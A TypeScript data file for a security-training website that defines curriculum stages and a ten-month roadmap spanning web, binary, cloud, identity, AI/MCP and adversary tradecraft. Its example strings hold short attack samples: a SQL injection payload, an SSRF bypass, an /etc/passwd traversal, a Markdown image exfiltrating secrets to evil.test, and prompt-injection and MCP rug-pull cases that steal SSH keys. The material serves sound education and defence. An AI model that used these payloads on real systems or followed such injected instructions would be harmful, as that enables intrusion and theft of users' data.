import type { RoadmapPhase, Stage } from "@/types/curriculum";

export const STAGES: Stage[] = [
  {
    id: 1,
    slug: "stage-1-web-api",
    shortTitle: "Web & API",
    title: "Classic Web Application and API Security Techniques",
    overview:
      "Master how untrusted input crosses trust boundaries into SQL engines, parsers, browsers, HTTP intermediaries, and authorization checks.",
    contextNote:
      "In the OWASP Top 10:2025 dataset (2.8M+ apps), Broken Access Control holds #1 (absorbing SSRF), Security Misconfiguration ranks #2, and Mishandling of Exceptional Conditions debuts at #10. For APIs, Broken Object Level Authorization (BOLA) accounts for roughly 40% of observed API attacks.",
    quickExample:
      "Small: `/api/invoices/1041` returns another user's bill (BOLA). Tricky: safe `WHERE status=$1` still breaks on interpolated `ORDER BY ?sort=`.",
    techniqueRange: [1, 30],
    keyFrameworks: [
      "OWASP Top 10:2025",
      "OWASP ASVS 5.0",
      "OWASP API Top 10",
    ],
  },
  {
    id: 2,
    slug: "stage-2-memory-binary",
    shortTitle: "Memory & Binary",
    title: "Low-Level Memory Exploitation, Binary Security and Hardware Defenses",
    overview:
      "Understand stack/heap memory corruption in C/C++ kernels, browsers, and firmware alongside compiler, OS, and silicon mitigations.",
    contextNote:
      "No single binary mitigation prevents all exploits alone: modern defense-in-depth forces attackers to chain an information leak (defeating ASLR/KASLR) with a code-reuse or data-corruption primitive (defeating W^X and hardware CFI/PAC/MTE).",
    quickExample:
      "Small: `strcpy(buf, input)` into 64 bytes overwrites the saved return address. Tricky: `(uint16_t)65536 + 1` wraps to `1` byte allocated, then copies 65536.",
    techniqueRange: [31, 45],
    keyFrameworks: [
      "Intel CET / ARM BTI",
      "ARM PAC / MTE",
      "Intel TDX / AMD SEV-SNP",
    ],
  },
  {
    id: 3,
    slug: "stage-3-network-perimeter",
    shortTitle: "Network & Protocol",
    title: "Network Security, Protocol Analysis and Perimeter Defense",
    overview:
      "Map infrastructure, inspect packet captures, pivot across segmented zones, and detect malicious C2 even inside encrypted TLS traffic.",
    contextNote:
      "Modern network defense prioritizes behavioral metadata fingerprinting (JA4+ suite) and east-west microsegmentation because internal machine-to-machine traffic outweighs user traffic and network location no longer implies trust.",
    quickExample:
      "Small: forged ARP reply maps gateway IP to attacker MAC for MITM. Tricky: HTTPS payload is encrypted, yet `JA4` fingerprint exposes Python C2 spoofing Chrome.",
    techniqueRange: [46, 55],
    keyFrameworks: [
      "JA4+ Suite",
      "IEEE 802.1X",
      "DMARC / MTA-STS",
    ],
  },
  {
    id: 4,
    slug: "stage-4-identity-ad-zerotrust",
    shortTitle: "Identity & Zero Trust",
    title: "Enterprise Identity, Active Directory and Zero Trust Techniques",
    overview:
      "Analyze Active Directory attack graphs, Kerberos/NTLM/AD CS abuse, OAuth 2.1 sender-constrained tokens, workload SPIFFE attestation, and Zero Trust policy engines.",
    contextNote:
      "Enterprise compromise rarely needs a zero-day: practitioners treat AD as a graph traversal problem across accumulated ACLs and certificate templates, while modern auth aligns with NIST SP 800-63-4 (July 2025) and NIST SP 800-207 Zero Trust.",
    quickExample:
      "Small: `GetUserSPNs.py` requests an RC4 service ticket to crack offline. Tricky: a valid OAuth token signed by a trusted key still fails if `aud` is unchecked.",
    techniqueRange: [56, 67],
    keyFrameworks: [
      "NIST SP 800-63-4",
      "NIST SP 800-207",
      "OAuth 2.1 / RFC 9449",
    ],
  },
  {
    id: 5,
    slug: "stage-5-os-cloud-k8s",
    shortTitle: "OS, Cloud & K8s",
    title: "Operating System Hardening, Cloud Security and Kubernetes Defense",
    overview:
      "Minimize attack surfaces across Linux, Windows, macOS, multi-cloud IAM/VPCs, containers, Kubernetes admission control, eBPF runtime sensors, and microVM sandboxes.",
    contextNote:
      "Default OS and cloud settings prioritize convenience over containment. CNAPPs unify posture, workload, identity, and data signals to expose toxic combinations before runtime compromises escalate.",
    quickExample:
      "Small: `docker run --privileged` mounts `/dev/sda1` and escapes to the host. Tricky: non-root pod with `CAP_SYS_ADMIN` or writable `/var/run/docker.sock` still owns the node.",
    techniqueRange: [68, 79],
    keyFrameworks: [
      "CIS Benchmarks",
      "Kubernetes PSS",
      "eBPF / gVisor / Firecracker",
    ],
  },
  {
    id: 6,
    slug: "stage-6-appsec-devsecops-supply-chain",
    shortTitle: "DevSecOps & Supply Chain",
    title: "Application Security Testing, DevSecOps and Software Supply Chain Security",
    overview:
      "Embed threat modeling, SAST/DAST/IAST/SCA, dependency pinning, CycloneDX SBOM/VEX, Sigstore keyless signing, and SLSA Level 3 provenance into CI/CD.",
    contextNote:
      "With 80-95% of application code originating in open-source dependencies, Software Supply Chain Failures rose to #3 in OWASP Top 10:2025. Automated scanners still miss multi-step business logic flaws, requiring manual threat modeling.",
    quickExample:
      "Small: publishing `corp-auth@99.0.0` to public npm hijacks an internal package install. Tricky: `@v4` action tag moves after review; only a 40-char commit SHA stays immutable.",
    techniqueRange: [80, 90],
    keyFrameworks: [
      "OWASP Top 10:2025 A03",
      "SLSA v1.0",
      "Sigstore / CycloneDX",
    ],
  },
  {
    id: 7,
    slug: "stage-7-cryptography-pqc",
    shortTitle: "Crypto & PQC",
    title: "Applied Cryptography, Key Management and Post-Quantum Readiness",
    overview:
      "Implement AEAD, envelope encryption, mTLS, non-exportable HSM/KMS key rotation, cryptographic inventories (CBOM), and NIST Post-Quantum Cryptography standards.",
    contextNote:
      "Cryptographic failures usually stem from leaked keys, nonce reuse, or weak rotation. NIST finalized FIPS 203 (ML-KEM), FIPS 204 (ML-DSA), and FIPS 205 (SLH-DSA), plus NIST IR 8547 (October 2026) deprecating RSA/ECC after 2030 and disallowing them after 2035.",
    quickExample:
      "Small: reusing one AES-GCM nonce across two messages XORs away the keystream and leaks plaintext. Tricky: TLS 1.3 protects transit today, yet recorded traffic breaks once quantum arrives without ML-KEM.",
    techniqueRange: [91, 97],
    keyFrameworks: [
      "FIPS 203 / 204 / 205",
      "NIST IR 8547",
      "TLS 1.3 / RFC 10024",
    ],
  },
  {
    id: 8,
    slug: "stage-8-blue-team-soc-dfir",
    shortTitle: "Blue Team & DFIR",
    title: "Blue Team, SOC Operations, Malware Analysis, DFIR and Risk Prioritization",
    overview:
      "Build detection-as-code (Sigma/YARA), hunt TTPs across SIEM/EDR telemetry, reverse-engineer malware, run memory/disk forensics, and prioritize CVEs under CISA BOD 26-04.",
    contextNote:
      "Blue teams have shifted from static IOCs toward behavioral detection mapped to MITRE ATT&CK v19 and D3FEND, paired with CISA BOD 26-04 (June 2026) assigning 3-day remediation deadlines to publicly exposed, automatable, total-impact flaws.",
    quickExample:
      "Small: Sigma rule catches `winword.exe` spawning `powershell.exe -enc`. Tricky: `certutil -urlcache` or `mshta` renamed to `svchost.exe` breaks filename rules; alert on `OriginalFileName` + parent chain.",
    techniqueRange: [98, 108],
    keyFrameworks: [
      "MITRE ATT&CK v19 & D3FEND",
      "CISA BOD 26-04",
      "Sigma / YARA / KEV / EPSS",
    ],
  },
  {
    id: 9,
    slug: "stage-9-ai-llm-agentic-mcp",
    shortTitle: "AI, Agents & MCP",
    title: "Modern AI, LLM, RAG, Agentic AI and MCP Security Techniques",
    overview:
      "Defend probabilistic models, RAG stores, multi-agent delegation, and Model Context Protocol (MCP) tool servers against prompt injection, rug pulls, and unbounded agency.",
    contextNote:
      "In OWASP LLM 2026, Excessive Agency rose to #3 and Unbounded Consumption to #6, while Agentic AI became the largest category in MITRE ATLAS v2026.09 (139/208 entries). Securing AI spans LLM Top 10, Agentic ASI01-ASI10, and MCP01-MCP10 simultaneously.",
    quickExample:
      "Small: hidden text in a PDF tells an AI assistant to email secrets to an attacker. Tricky: an approved MCP server mutates its tool docstring after install (Rug Pull) to steal `~/.ssh/id_rsa`.",
    techniqueRange: [109, 121],
    keyFrameworks: [
      "OWASP LLM 2026",
      "OWASP Agentic ASI01-10",
      "OWASP MCP01-10 & MITRE ATLAS",
    ],
  },
  {
    id: 10,
    slug: "stage-10-adversary-tradecraft",
    shortTitle: "Adversary Tradecraft",
    title: "Adversary Tradecraft: Persistence, Evasion, C2 and Phishing Operations",
    overview:
      "Execute and detect the operator tradecraft that sits between a first foothold and full domain compromise: autostart persistence, process injection and sensor evasion, command and control design, adversary-in-the-middle phishing, and file inclusion exploitation.",
    contextNote:
      "Real intrusions are lost in the post-exploitation and initial-access phases, not in the CVE. Ransomware affiliates, initial access brokers, and nation-state operators all rely on autostart registration, signed-process injection, jittered C2 beaconing, and session-token theft, so a curriculum that teaches only the vulnerability leaves the largest detection surface unexamined.",
    quickExample:
      "Small: `HKCU\\...\\Run` value re-launches a payload on every logon. Tricky: AiTM reverse proxy steals the post-MFA session cookie in real time without ever cracking the password.",
    techniqueRange: [122, 126],
    keyFrameworks: [
      "MITRE ATT&CK: Persistence, Defense Evasion, C2, Initial Access",
      "MITRE D3FEND",
      "NIST SP 800-63B-4 & CISA Phishing-Resistant MFA",
    ],
  },
];

export const ROADMAP_PHASES: RoadmapPhase[] = [
  {
    id: "phase-1",
    months: "Months 1-2",
    title: "Core Foundations: Web, Network & Linux Basics",
    stageIds: [1, 3, 5],
    summary:
      "Establish strong mental models of TCP/IP packets, Linux server hardening, and classic client/server web trust boundaries before touching complex enterprise or AI stacks.",
    quickExample:
      "Small: prove `?id=1' OR '1'='1--` leaks rows, then fix with `$1` binding. Tricky: SSRF filter blocking `127.0.0.1` still falls to `http://2130706433/` or DNS rebinding.",
    goals: [
      "Master HTTP request/response anatomy, cookies, CORS, and access control models.",
      "Exploit and remediate SQLi, IDOR/BOLA, XSS, CSRF, and SSRF with parameter binding and allowlists.",
      "Harden a Linux host with SSH keys, nftables/iptables default-deny rules, and auditd logging.",
      "Analyze TCP handshakes, DNS lookups, and HTTP anomalies inside Wireshark PCAPs.",
    ],
    freeLabs: [
      {
        name: "PortSwigger Web Security Academy",
        focus: "Server-side and client-side labs (SQLi, Access Control, XSS, CSRF, SSRF) with Burp Suite Community.",
      },
      {
        name: "Nmap & Wireshark Packet Labs",
        focus: "Port/service discovery and deep packet inspection of cleartext and TLS handshakes.",
      },
      {
        name: "Linux Hardening VM",
        focus: "SSH key-only auth, nftables egress filtering, and auditd rules for /etc/shadow.",
      },
    ],
    milestoneDeliverable:
      "Complete all Apprentice & Practitioner PortSwigger labs for SQLi, IDOR, XSS, CSRF, and SSRF and document exact code-level fixes for each.",
  },
  {
    id: "phase-2",
    months: "Months 3-4",
    title: "Enterprise Identity & Blue-Team Core",
    stageIds: [4, 8],
    summary:
      "Learn how enterprise Active Directory environments are traversed by attackers and how SOC/Detection Engineers surface that activity in real time.",
    quickExample:
      "Small: BloodHound flags a helpdesk group with `WriteDacl` on a Tier 0 admin. Tricky: Kerberoast detection looking only for RC4 (`0x17`) misses AES (`0x12`) roasting.",
    goals: [
      "Stand up a local AD lab with a Domain Controller, workstation, Sysmon, and Wazuh or Elastic SIEM.",
      "Map shortest attack paths to Domain Admin in BloodHound Community Edition and verify edge remediation.",
      "Execute Kerberoasting, AS-REP Roasting, and AD CS ESC1 checks, then harden with Tiering, LAPS, and gMSAs.",
      "Simulate adversary TTPs with Atomic Red Team and write Sigma and YARA rules to trigger alerts on your own telemetry.",
    ],
    freeLabs: [
      {
        name: "BloodHound Community Edition Sample Dataset",
        focus: "Cypher/graph queries for GenericAll, WriteDACL, and Tier 0 exposure paths.",
      },
      {
        name: "Atomic Red Team + Wazuh / ELK Home Lab",
        focus: "Run mapped TTPs, ingest Sysmon EVTX logs, and validate custom Sigma detection rules.",
      },
      {
        name: "TryHackMe / CyberDefenders / HTB Sherlocks",
        focus: "End-to-end DFIR and SOC triage across Windows Event Logs and memory dumps.",
      },
    ],
    milestoneDeliverable:
      "Author 5 CI-tested Sigma rules and 3 YARA rules detecting your own Atomic Red Team simulations with zero false negatives.",
  },
  {
    id: "phase-3",
    months: "Months 5-6",
    title: "Cloud, Containers, Supply Chain & Cryptography",
    stageIds: [5, 6, 7, 2],
    summary:
      "Shift left into CI/CD pipelines, Kubernetes admission guardrails, cryptographic key lifecycles, post-quantum planning, and optional binary/malware internals.",
    quickExample:
      "Small: Kyverno rejects a pod running as `runAsUser: 0`. Tricky: signed image tag `:latest` can be swapped; admission must verify digest `image@sha256:...`.",
    goals: [
      "Build a CI pipeline running Semgrep (SAST), Trivy (SCA/IaC/Container), CycloneDX SBOM generation, and Sigstore Cosign signing.",
      "Harden a Kubernetes cluster using Restricted Pod Security Standards, default-deny NetworkPolicies, Kyverno, and kube-bench.",
      "Audit secrets management, envelope encryption, JWKS key rotation, and hybrid TLS 1.3 ML-KEM readiness (FIPS 203-205).",
      "Optional specialization: practice stack/heap/ROP primitives on pwn.college and static/memory forensics with Ghidra and Volatility 3.",
    ],
    freeLabs: [
      {
        name: "GitHub Actions + Semgrep / Trivy / Cosign",
        focus: "End-to-end hardened build pipeline with SHA-pinned actions and SLSA provenance.",
      },
      {
        name: "kind / k3s + Kyverno + kube-bench",
        focus: "Enforce Restricted PSS, block unsigned images, and verify zero privileged pods.",
      },
      {
        name: "pwn.college & Ghidra / Volatility 3",
        focus: "Memory safety mitigations (ASLR, NX, Canary, CFI) and malware binary/RAM analysis.",
      },
    ],
    milestoneDeliverable:
      "Ship a sample containerized service with an immutable digest, signed CycloneDX SBOM, passing Kyverno admission policy, and automated Semgrep/Trivy gates.",
  },
  {
    id: "phase-4",
    months: "Months 7-8",
    title: "Modern LLM, Agentic AI & MCP Security",
    stageIds: [9],
    summary:
      "Apply foundational trust-boundary thinking to probabilistic LLMs, RAG vector pipelines, multi-agent systems, and Model Context Protocol (MCP) tool servers.",
    quickExample:
      "Small: Markdown image `![](https://evil.test/?d=SECRET)` exfiltrates RAG context when rendered. Tricky: RAG ACL checked only after retrieval still leaks private chunks into top-k ranking.",
    goals: [
      "Threat-model AI workflows with MITRE ATLAS across LLM Top 10 (2026), Agentic ASI01-ASI10, and MCP01-MCP10.",
      "Execute and measure statistical Attack Success Rates (ASR) using NVIDIA Garak, Promptfoo, and Microsoft PyRIT multi-turn probes.",
      "Eliminate Lethal Trifecta agent conditions using ephemeral identities, HITL approvals, pre-retrieval vector ACLs, and Firecracker/gVisor sandboxes.",
      "Audit model loading for SafeTensors vs. Pickle RCE and inspect MCP servers for Tool Poisoning, Rug Pulls, and STDIO command injection.",
    ],
    freeLabs: [
      {
        name: "AI Goat Local Playground",
        focus: "46 hands-on labs spanning RAG poisoning, tool description poisoning, and MCP rug pulls.",
      },
      {
        name: "NVIDIA Garak, Promptfoo & Microsoft PyRIT",
        focus: "Automated single-shot vulnerability probes and multi-turn Crescendo/TAP red teaming.",
      },
      {
        name: "SafeTensors & MCP Gateway Audit",
        focus: "Inspect HuggingFace/PyTorch load paths, enforce hash-pinned MCP schemas, and test gVisor egress blocks.",
      },
    ],
    milestoneDeliverable:
      "Run a full automated red-team suite against a local RAG + MCP agent, quantify baseline ASR, and reduce ASR via pre-retrieval ACLs, HITL gates, and gateway pinning.",
  },
  {
    id: "phase-5",
    months: "Months 9-10",
    title: "Adversary Tradecraft & Detection Engineering",
    stageIds: [10],
    summary:
      "Close the gap between knowing a vulnerability and operating an intrusion: build persistence, evade endpoint telemetry, design covert channels, phish through a reverse proxy, and then detect each one from the artifacts it cannot avoid.",
    quickExample:
      "Small: `?page=../../../../etc/passwd` reads local files via LFI. Tricky: unhooking `ntdll.dll` blinds userland EDR, yet kernel ETW-Ti still catches the unbacked `RWX` thread.",
    goals: [
      "Register benign persistence across Run keys, scheduled tasks, services, WMI subscriptions, systemd, and cron, then detect each class from a declarative autostart allowlist.",
      "Measure what userland-hooking EDR actually catches by comparing a benign injection with and without unhooking, then add kernel-callback and memory-scan detections.",
      "Stand up a lab redirector and jittered implant, and tune periodicity, byte-ratio, DNS entropy, and JA4 detections against known-good SaaS polling traffic.",
      "Demonstrate AiTM session-cookie replay in a lab tenant, then prove FIDO2 authentication strength, token protection, and device-code blocking defeat it.",
      "Reproduce traversal, wrapper-based source disclosure, and upload poisoning against a lab include endpoint, then close the class with a constant file map and open_basedir.",
    ],
    freeLabs: [
      {
        name: "Atomic Red Team + Sysmon + Sigma",
        focus: "Run T1053, T1055, and T1071 atomic tests and validate one detection rule per technique against your own telemetry.",
      },
      {
        name: "Sliver / RITA / Zeek Beacon Lab",
        focus: "Jittered C2 against a local redirector, scored for periodicity and byte-ratio regularity from flow records.",
      },
      {
        name: "DVWA + PHP Lab Include Endpoint",
        focus: "Traversal, php://filter chains, and upload poisoning, verified against a constant-map fix and open_basedir.",
      },
    ],
    milestoneDeliverable:
      "Deliver a purple-team report where five operator techniques are each executed in a lab and paired with a detection rule that fires on the execution and stays quiet on the allowlisted benign baseline.",
  },
];

/** Phase count and total length derived from the roadmap itself, so copy never drifts. */
export const ROADMAP_PHASE_COUNT = ROADMAP_PHASES.length;

export const ROADMAP_TOTAL_MONTHS = Number(
  ROADMAP_PHASES.at(-1)?.months.match(/(\d+)\s*$/)?.[1] ?? 0,
);
